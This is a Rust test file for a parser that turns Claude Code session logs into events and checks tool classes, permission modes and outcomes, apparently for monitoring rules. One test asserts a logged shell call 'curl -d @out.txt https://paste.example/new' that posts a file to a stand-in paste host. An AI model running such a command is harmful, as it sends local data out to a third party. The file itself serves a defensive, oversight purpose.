use makowire::event::*;
use makowire::sources::{Position, SourceKind, Stats, read};
use std::io::Cursor;

fn sample() -> (Vec<Event>, Stats) {
    read_all(include_bytes!("samples/claude_code/basic.jsonl"))
}

fn read_all(bytes: &[u8]) -> (Vec<Event>, Stats) {
    let mut events = vec![];
    let stats = read(
        SourceKind::ClaudeCode,
        Cursor::new(bytes),
        "sample.jsonl",
        None,
        &mut Position::default(),
        |e| {
            events.push(e);
            Ok(())
        },
    )
    .unwrap();
    (events, stats)
}

#[test]
fn turns_records_into_events_in_order() {
    let (events, _) = sample();
    use Kind::*;
    let kinds: Vec<Kind> = events.iter().map(|e| e.kind).collect();
    assert_eq!(
        kinds,
        [
            Session, Prompt, Response, ToolCall, ToolResult, Prompt, Context, Context, Prompt,
            ToolCall, ToolResult, ToolCall, ToolResult, ToolCall, Prompt
        ]
    );
}

#[test]
fn counts_everything_it_does_not_understand() {
    let (_, stats) = sample();
    assert_eq!(stats.broken, 2, "cut-off JSON and 5,000 nested lists");
    let unknown: Vec<_> = stats.unknown.keys().map(String::as_str).collect();
    assert_eq!(unknown, ["assistant/future_block", "some-future-type"]);
    assert_eq!(stats.not_understood(), 4);
    assert_eq!((stats.records, stats.events), (20, 15));
    assert!(stats.unfinished);
}

#[test]
fn tool_calls_carry_what_rules_need() {
    let (events, _) = sample();
    let calls: Vec<_> = events
        .iter()
        .filter(|e| e.kind == Kind::ToolCall)
        .map(|e| (e.tool.as_ref().unwrap(), e.target.clone(), e))
        .collect();

    assert_eq!(calls[0].0.class, Some(ToolClass::Read));
    assert_eq!(
        calls[0].1,
        Some(Target::File("/home/sam/shop-api/src/deploy.ts".into()))
    );

    assert_eq!(calls[1].0.class, Some(ToolClass::Shell));
    assert_eq!(calls[1].1, Some(Target::Host("paste.example".into())));
    assert_eq!(
        calls[1].2.text.as_deref(),
        Some("curl -d @out.txt https://paste.example/new")
    );

    assert_eq!(calls[2].0.class, Some(ToolClass::Mcp));
    assert_eq!(calls[2].0.server.as_deref(), Some("tracker"));
    assert_eq!(calls[3].2.agent, "a7");
}

#[test]
fn results_say_what_happened() {
    let (events, _) = sample();
    let outcomes: Vec<_> = events.iter().filter_map(|e| e.outcome).collect();
    assert_eq!(outcomes, [Outcome::Ok, Outcome::Error, Outcome::Denied]);
}

#[test]
fn permission_mode_is_carried_forward_and_never_guessed() {
    let (events, _) = sample();
    let levels: Vec<_> = events.iter().map(|e| e.permission.level).collect();
    assert_eq!(levels[0], None, "not recorded yet");
    assert!(events[0].missing.contains(&"permission"));
    assert_eq!(levels[3], Some(Level::Ask), "tool call after the prompt");
    assert_eq!(levels[9], Some(Level::Off));
    assert_eq!(levels[14], None, "a mode this version doesn't know");
    assert_eq!(events[14].permission.raw.as_deref(), Some("brand-new-mode"));
}

#[test]
fn changing_folder_does_not_change_the_project() {
    let (events, _) = sample();
    let curl = &events[9];
    assert_eq!(curl.cwd.as_deref(), Some("/tmp"));
    assert_eq!(curl.project.root.as_deref(), Some("/home/sam/shop-api"));
}

#[test]
fn ids_are_stable_and_unique() {
    let ids = |events: Vec<Event>| events.into_iter().map(|e| e.id).collect::<Vec<_>>();
    let first = ids(sample().0);
    assert_eq!(first, ids(sample().0));
    let unique: std::collections::HashSet<_> = first.iter().collect();
    assert_eq!(unique.len(), first.len());
}

#[test]
fn an_oversized_line_is_counted_and_skipped() {
    let mut bytes = vec![b'x'; 33 * 1024 * 1024];
    bytes.extend_from_slice(b"\n{\"type\":\"user\",\"message\":{\"content\":\"hi\"}}\n");
    let (events, stats) = read_all(&bytes);
    assert_eq!((stats.broken, events.len()), (1, 1));
    assert_eq!(events[0].source.line, 2);
    assert!(events[0].missing.contains(&"time"));
}
